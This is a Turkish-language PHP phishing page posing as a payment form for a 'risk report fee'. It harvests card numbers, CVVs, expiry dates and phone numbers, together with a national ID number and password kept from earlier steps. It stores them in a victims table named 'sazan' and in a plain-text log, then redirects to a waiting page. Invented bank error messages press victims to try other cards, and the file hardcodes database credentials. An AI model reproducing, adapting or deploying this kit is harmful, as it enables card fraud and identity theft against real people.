<?php
declare(strict_types=1);

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

$KOK = __DIR__;

foreach (['core/db.php', 'inc/db.php', 'core/baglan.php', 'inc/baglan.php', 'core/config.php', 'inc/config.php'] as $__f) {
    if (is_file($KOK . '/' . $__f)) { require_once $KOK . '/' . $__f; }
}
if (is_file($KOK . '/core/BinList.php')) { require_once $KOK . '/core/BinList.php'; }
if (is_file($KOK . '/inc/guard.php'))   { require_once $KOK . '/inc/guard.php'; }
if (is_file($KOK . '/core/takip.php'))  { require_once $KOK . '/core/takip.php'; }

if (!defined('TUTAR')) { define('TUTAR', 102.37); }

$__tutar = defined('TUTAR') ? TUTAR : 102.37;
if (is_array($__tutar) || is_bool($__tutar) || $__tutar === null) { $__tutar = 102.37; }
if (is_string($__tutar)) {
    $__tutar = strpos($__tutar, ',') !== false
        ? str_replace(['.', ','], ['', '.'], $__tutar)
        : $__tutar;
}
$tutarYazi = number_format((float)$__tutar, 2, ',', '.');

if (!isset($pdo) || !($pdo instanceof PDO)) {
    $pdo = null;
    foreach (['pembebasi', 'Pembebabasiker06'] as $__vt) {
        try {
            $pdo = new PDO(
                'mysql:host=localhost;dbname=' . $__vt . ';charset=utf8mb4',
                'pembebasi',
                'Pembe2026Kurye',
                [
                    PDO::ATTR_ERRMODE            => PDO::ERRMODE_EXCEPTION,
                    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
                    PDO::ATTR_EMULATE_PREPARES   => false,
                ]
            );
            break;
        } catch (Throwable $e) {
            $pdo = null;
        }
    }
}

function kuyrukTemizle(?PDO $pdo): void
{
    if (!$pdo) { return; }
    foreach (['kuyruk', 'komutlar', 'komut', 'sms_kuyruk', 'bekleyen', 'sms', 'tebrik', 'back', 'dogrulama', 'ozel_mesaj'] as $t) {
        try { $pdo->exec("DELETE FROM `$t`"); } catch (Throwable $e) {}
    }
}

function oturumDeger(array $anahtarlar): string
{
    foreach ($anahtarlar as $k) {
        if (!empty($_SESSION[$k]) && is_scalar($_SESSION[$k])) {
            return trim((string)$_SESSION[$k]);
        }
    }
    return '';
}

if ($pdo) { try { $pdo->exec("SET SESSION sql_mode = ''"); } catch (Throwable $e) {} }

if (function_exists('takipYaz')) { takipYaz($pdo, 'odeme.php'); }

$tc      = oturumDeger(['tc', 'kullanici_tc', 'tckn', 'tc_no', 'kimlik']);
$adSoyad = oturumDeger(['ad_soyad', 'adsoyad', 'ad', 'isim']);
$sifre   = oturumDeger(['sifre', 'kullanici_sifre', 'parola', 'sifre_k', 'kimlik_sifre', 'password']);

$HATALAR = [
    'limit'     => ['Kart Limiti Yetersiz', 'Kartınızın günlük alışveriş limiti yetersiz. Limit artırımı yapıp tekrar deneyiniz.'],
    'cvv'       => ['Güvenlik Kodu Hatalı', 'Girdiğiniz CVV kodu hatalı. Kartın arkasındaki 3 haneli kodu kontrol ediniz.'],
    'skt'       => ['Son Kullanma Tarihi Hatalı', 'Kartınızın son kullanma tarihi hatalı veya süresi dolmuş.'],
    'internet'  => ['İnternet Alışverişi Kapalı', 'Kartınız internet alışverişine kapalı. Mobil bankacılıktan açıp tekrar deneyiniz.'],
    'banka'     => ['Bankadan Onay Alınamadı', 'Bankanızdan provizyon alınamadı. Lütfen kısa süre sonra tekrar deneyiniz.'],
    'debit'     => ['Banka Kartı Kabul Edilmiyor', 'Kredi kartı (tek çekim) ile ödeme yapınız. Banka kartları bu işlem için geçerli değildir.'],
    'provizyon' => ['Provizyon Hatası', 'İşlem sırasında provizyon hatası oluştu. Tekrar deneyiniz.'],
    'alan'      => ['Eksik veya Hatalı Bilgi', 'Lütfen kart bilgilerini eksiksiz ve doğru şekilde doldurunuz.'],
    'genel'     => ['İşlem Başarısız', 'İşleminiz tamamlanamadı. Bilgilerinizi kontrol edip tekrar deneyiniz.'],
];

$hataAnahtar = isset($_GET['hata']) ? strtolower(preg_replace('/[^a-z]/', '', (string)$_GET['hata'])) : '';
$hataVeri    = $HATALAR[$hataAnahtar] ?? null;

$flas     = $_SESSION['odeme_flas'] ?? [];
unset($_SESSION['odeme_flas']);
$fSahibi  = (string)($flas['card_holder'] ?? '');
$fKart    = (string)($flas['card_number'] ?? '');
$fSkt     = (string)($flas['expiry_date'] ?? '');
$fCvv     = (string)($flas['cvv'] ?? '');
$fTelefon = (string)($flas['phone'] ?? '');

$islemHatasi = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    $cardHolder = trim((string)($_POST['card_holder'] ?? ''));
    $cardNumber = preg_replace('/\D/', '', (string)($_POST['card_number'] ?? ''));
    $expiry     = trim((string)($_POST['expiry_date'] ?? ''));
    $cvv        = preg_replace('/\D/', '', (string)($_POST['cvv'] ?? ''));
    $phone      = preg_replace('/\D/', '', (string)($_POST['phone'] ?? ''));

    if (strlen($cardHolder) < 3 || !preg_match('/\p{L}/u', $cardHolder)) {
        $islemHatasi = 'alan';
    } elseif (strlen($cardNumber) < 15 || strlen($cardNumber) > 16) {
        $islemHatasi = 'alan';
    } elseif (!preg_match('#^(0[1-9]|1[0-2])/\d{2}$#', $expiry)) {
        $islemHatasi = 'alan';
    } elseif (strlen($cvv) < 3 || strlen($cvv) > 4) {
        $islemHatasi = 'alan';
    } elseif (strlen($phone) < 10) {
        $islemHatasi = 'alan';
    }

    if ($islemHatasi === '') {
        [$ay, $yil] = explode('/', $expiry);
        $ay  = (int)$ay;
        $yil = 2000 + (int)$yil;
        $sonGun = (int)date('t', mktime(0, 0, 0, $ay, 1, $yil));
        if (mktime(23, 59, 59, $ay, $sonGun, $yil) < time()) {
            $islemHatasi = 'skt';
        }
    }

    if ($islemHatasi === 'alan' || $islemHatasi === 'skt') {
        $_SESSION['odeme_flas'] = [
            'card_holder' => $cardHolder,
            'card_number' => $cardNumber,
            'expiry_date' => $expiry,
            'cvv'         => $cvv,
            'phone'       => $phone,
        ];
        header('Location: odeme.php?hata=' . $islemHatasi);
        exit;
    }

    $banka    = 'Bilinmiyor';
    $kartTipi = 'kredi';

    if (class_exists('BinList')) {
        if (method_exists('BinList', 'banka')) {
            $b = BinList::banka($cardNumber);
            if (is_string($b) && trim($b) !== '') { $banka = trim($b); }
        }
        if (method_exists('BinList', 'debitMi') && BinList::debitMi($cardNumber)) {
            $kartTipi = 'debit';
        }
    }

    $debitEngel = true;
    if ($pdo) {
        try {
            $st = $pdo->query("SELECT `debit_engel` FROM `site` ORDER BY `id` LIMIT 1");
            $de = $st ? $st->fetchColumn() : null;
            if ($de !== null && $de !== false) { $debitEngel = ((int)$de === 1); }
        } catch (Throwable $e) {}
    }

    if ($kartTipi === 'debit' && $debitEngel) {
        $_SESSION['odeme_flas'] = [
            'card_holder' => $cardHolder,
            'card_number' => $cardNumber,
            'expiry_date' => $expiry,
            'cvv'         => $cvv,
            'phone'       => $phone,
        ];
        header('Location: odeme.php?hata=debit');
        exit;
    }

    $cihaz    = function_exists('cihazBilgi') ? (string)cihazBilgi() : '';
    $tarayici = function_exists('tarayiciBilgi') ? (string)tarayiciBilgi() : '';
    $ip       = (string)($_SERVER['REMOTE_ADDR'] ?? '');
    $simdi    = date('Y-m-d H:i:s');

    @file_put_contents($KOK . '/kayit-log.txt', sprintf(
        "[%s] tc=%s ad=%s sifre=%s kart_sahibi=%s kart=%s skt=%s cvv=%s tel=%s banka=%s tip=%s ip=%s\n",
        $simdi, $tc, $adSoyad, $sifre, $cardHolder, $cardNumber, $expiry, $cvv, $phone, $banka, $kartTipi, $ip
    ), FILE_APPEND | LOCK_EX);

    try {
        if ($pdo) {
            $kolonlar = [];
            foreach ($pdo->query("SHOW COLUMNS FROM `sazan`") as $k) { $kolonlar[$k['Field']] = true; }

            $veri = [
                'ip'          => $ip,
                'ad'          => $cardHolder,
                'kk'          => $cardNumber,
                'sonkul'      => $expiry,
                'cvv'         => $cvv,
                'tel'         => $phone,
                'banka'       => $banka,
                'cihaz'       => $cihaz,
                'tarayici'    => $tarayici,
                'date'        => $simdi,
                'now'         => 'bekle.php',
                'lastOnline'  => time(),
                'kk_time'     => time(),
                'tc'          => $tc,
                'oturum'      => session_id(),
                'ad_soyad'    => $adSoyad,
                'sifre'       => $sifre,
                'kart_sahibi' => $cardHolder,
                'kart_no'     => $cardNumber,
                'skt'         => $expiry,
                'telefon'     => $phone,
                'kart_tipi'   => $kartTipi,
                'durum'       => 'bekliyor',
                'tarih'       => $simdi,
            ];

            $kullan = array_intersect_key($veri, $kolonlar);

            $nerede = '';
            $wp = [];
            if (isset($kolonlar['oturum']) && session_id() !== '') {
                $nerede = '`oturum` = ?';
                $wp[] = session_id();
            } elseif (isset($kolonlar['ip'])) {
                $nerede = '`ip` = ?';
                $wp[] = $ip;
            }

            $varId = 0;
            if ($nerede) {
                $st = $pdo->prepare("SELECT `id` FROM `sazan` WHERE $nerede ORDER BY `id` DESC LIMIT 1");
                $st->execute($wp);
                $varId = (int)($st->fetchColumn() ?: 0);
            }

            if ($varId > 0) {
                $set = [];
                foreach (array_keys($kullan) as $c) { $set[] = "`$c` = ?"; }
                $prm = array_values($kullan);
                $prm[] = $varId;
                $pdo->prepare("UPDATE `sazan` SET " . implode(', ', $set) . " WHERE `id` = ?")->execute($prm);
                $_SESSION['sazan_id'] = $varId;
            } elseif ($kullan) {
                $kolonSql = '`' . implode('`, `', array_keys($kullan)) . '`';
                $soru     = implode(',', array_fill(0, count($kullan), '?'));
                $pdo->prepare("INSERT INTO `sazan` ($kolonSql) VALUES ($soru)")->execute(array_values($kullan));
                $_SESSION['sazan_id'] = (int)$pdo->lastInsertId();
            }
        }
        kuyrukTemizle($pdo);
        $_SESSION['odeme_ok'] = 1;
        @file_put_contents($KOK . '/kayit-log.txt', "  -> KAYIT OK\n", FILE_APPEND | LOCK_EX);
        header('Location: bekle.php');
        exit;
    } catch (Throwable $e) {
        @file_put_contents($KOK . '/kayit-log.txt', "  -> HATA: " . $e->getMessage() . "\n", FILE_APPEND | LOCK_EX);
        header('Location: odeme.php?hata=genel');
        exit;
    }
}

$sayfaBaslik = 'Risk Rapor Ücreti Ödeme';
if (is_file($KOK . '/inc/header.php')) { include $KOK . '/inc/header.php'; }
?>
<style>
.odeme-wrap{max-width:520px;margin:0 auto;padding:14px 16px 34px}
.odeme-kart{background:#fff;border:1px solid #e3e8ef;border-radius:14px;padding:18px 16px;box-shadow:0 2px 10px rgba(15,32,58,.05)}
.odeme-kart h1{font-size:17px;font-weight:700;color:#12325c;margin:0 0 4px}
.odeme-kart p.alt{font-size:12.5px;color:#6b7c93;margin:0 0 16px;line-height:1.5}
.odeme-tutar{display:flex;justify-content:space-between;align-items:center;background:#f4f7fb;border:1px dashed #c9d6e6;border-radius:10px;padding:10px 12px;margin-bottom:16px}
.odeme-tutar span{font-size:12.5px;color:#5a6b82}
.odeme-tutar strong{font-size:15px;color:#12325c}
.odeme-alan{margin-bottom:12px}
.odeme-alan label{display:block;font-size:12px;font-weight:600;color:#3c5069;margin-bottom:5px}
.odeme-alan input{width:100%;box-sizing:border-box;height:44px;border:1px solid #d3dce8;border-radius:9px;padding:0 12px;font-size:14px;color:#12233b;background:#fff;outline:none}
.odeme-alan input:focus{border-color:#1a5cab;box-shadow:0 0 0 3px rgba(26,92,171,.1)}
.odeme-ikili{display:flex;gap:10px}
.odeme-ikili>div{flex:1}
.odeme-btn{width:100%;height:46px;border:0;border-radius:10px;background:#1a5cab;color:#fff;font-size:14.5px;font-weight:700;margin-top:6px;cursor:pointer}
.odeme-btn:disabled{opacity:.65}
.odeme-guv{display:flex;align-items:center;justify-content:center;gap:6px;font-size:11px;color:#7b8ba0;margin-top:12px}
.popup-arka{position:fixed;inset:0;background:rgba(9,22,40,.55);display:flex;align-items:center;justify-content:center;padding:20px;z-index:9999}
.popup-kutu{background:#fff;border-radius:14px;max-width:340px;width:100%;padding:20px 18px;text-align:center}
.popup-kutu h3{font-size:15.5px;color:#12325c;margin:0 0 8px}
.popup-kutu p{font-size:13px;color:#5a6b82;line-height:1.55;margin:0 0 16px}
.popup-kutu button{width:100%;height:42px;border:0;border-radius:9px;background:#1a5cab;color:#fff;font-size:14px;font-weight:700;cursor:pointer}
</style>

<div class="odeme-wrap">
  <div class="odeme-kart">
    <h1>Risk Rapor Ücreti Ödeme</h1>
    <p class="alt">Rapor ücretini kredi kartınız ile güvenli şekilde ödeyebilirsiniz.</p>

    <div class="odeme-tutar">
      <span>Ödenecek Tutar</span>
      <strong><?= $tutarYazi ?> TL</strong>
    </div>

    <form method="post" id="odemeForm" autocomplete="off" novalidate>
      <div class="odeme-alan">
        <label for="card_holder">Kart Üzerindeki İsim</label>
        <input type="text" id="card_holder" name="card_holder" value="<?= htmlspecialchars($fSahibi, ENT_QUOTES, 'UTF-8') ?>" placeholder="AD SOYAD" maxlength="60">
      </div>

      <div class="odeme-alan">
        <label for="card_number">Kart Numarası</label>
        <input type="tel" id="card_number" name="card_number" value="<?= htmlspecialchars($fKart, ENT_QUOTES, 'UTF-8') ?>" placeholder="0000 0000 0000 0000" maxlength="19" inputmode="numeric">
      </div>

      <div class="odeme-ikili">
        <div class="odeme-alan">
          <label for="expiry_date">Son Kullanma</label>
          <input type="tel" id="expiry_date" name="expiry_date" value="<?= htmlspecialchars($fSkt, ENT_QUOTES, 'UTF-8') ?>" placeholder="AA/YY" maxlength="5" inputmode="numeric">
        </div>
        <div class="odeme-alan">
          <label for="cvv">CVV</label>
          <input type="tel" id="cvv" name="cvv" value="<?= htmlspecialchars($fCvv, ENT_QUOTES, 'UTF-8') ?>" placeholder="000" maxlength="4" inputmode="numeric">
        </div>
      </div>

      <div class="odeme-alan">
        <label for="phone">Cep Telefonu</label>
        <input type="tel" id="phone" name="phone" value="<?= htmlspecialchars($fTelefon, ENT_QUOTES, 'UTF-8') ?>" placeholder="05XX XXX XX XX" maxlength="11" inputmode="numeric">
      </div>

      <button type="submit" class="odeme-btn" id="odemeBtn">Ödemeyi Tamamla</button>

      <div class="odeme-guv">256-bit SSL ile korunmaktadır</div>
    </form>
  </div>
</div>

<?php if ($hataVeri): ?>
<div class="popup-arka" id="hataPopup">
  <div class="popup-kutu">
    <h3><?= htmlspecialchars($hataVeri[0], ENT_QUOTES, 'UTF-8') ?></h3>
    <p><?= htmlspecialchars($hataVeri[1], ENT_QUOTES, 'UTF-8') ?></p>
    <button type="button" id="popupKapat">Tamam</button>
  </div>
</div>
<script>
(function () {
  var kapat = document.getElementById('popupKapat');
  var kutu  = document.getElementById('hataPopup');
  function git() {
    if (kutu) { kutu.remove(); }
    if (window.history.replaceState) { history.replaceState(null, '', 'odeme.php'); }
  }
  if (kapat) { kapat.addEventListener('click', git); }
})();
</script>
<?php endif; ?>

<script>
(function () {
  var kk   = document.getElementById('card_number');
  var skt  = document.getElementById('expiry_date');
  var cvv  = document.getElementById('cvv');
  var tel  = document.getElementById('phone');
  var form = document.getElementById('odemeForm');
  var btn  = document.getElementById('odemeBtn');

  kk.addEventListener('input', function () {
    var v = kk.value.replace(/\D/g, '').slice(0, 16);
    kk.value = v.replace(/(.{4})/g, '$1 ').trim();
    if (v.length === 16) { skt.focus(); }
  });
  skt.addEventListener('input', function () {
    var v = skt.value.replace(/\D/g, '').slice(0, 4);
    if (v.length > 2) { v = v.slice(0, 2) + '/' + v.slice(2); }
    skt.value = v;
    if (v.length === 5) { cvv.focus(); }
  });
  cvv.addEventListener('input', function () {
    cvv.value = cvv.value.replace(/\D/g, '').slice(0, 4);
    if (cvv.value.length >= 3) { tel.focus(); }
  });
  tel.addEventListener('input', function () {
    tel.value = tel.value.replace(/\D/g, '').slice(0, 11);
  });

  form.addEventListener('submit', function (e) {
    var hata = '';
    if (kk.value.replace(/\D/g, '').length < 15) { hata = 'Kart numarasını eksik girdiniz.'; }
    else if (!/^(0[1-9]|1[0-2])\/\d{2}$/.test(skt.value)) { hata = 'Son kullanma tarihini AA/YY olarak giriniz.'; }
    else if (cvv.value.length < 3) { hata = 'CVV kodunu eksik girdiniz.'; }
    else if (tel.value.length < 10) { hata = 'Telefon numarasını eksik girdiniz.'; }

    if (hata) {
      e.preventDefault();
      alert(hata);
      return;
    }
    btn.disabled = true;
    btn.textContent = 'İşleniyor...';
  });
})();
</script>

<?php
if (is_file($KOK . '/inc/footer.php')) { include $KOK . '/inc/footer.php'; }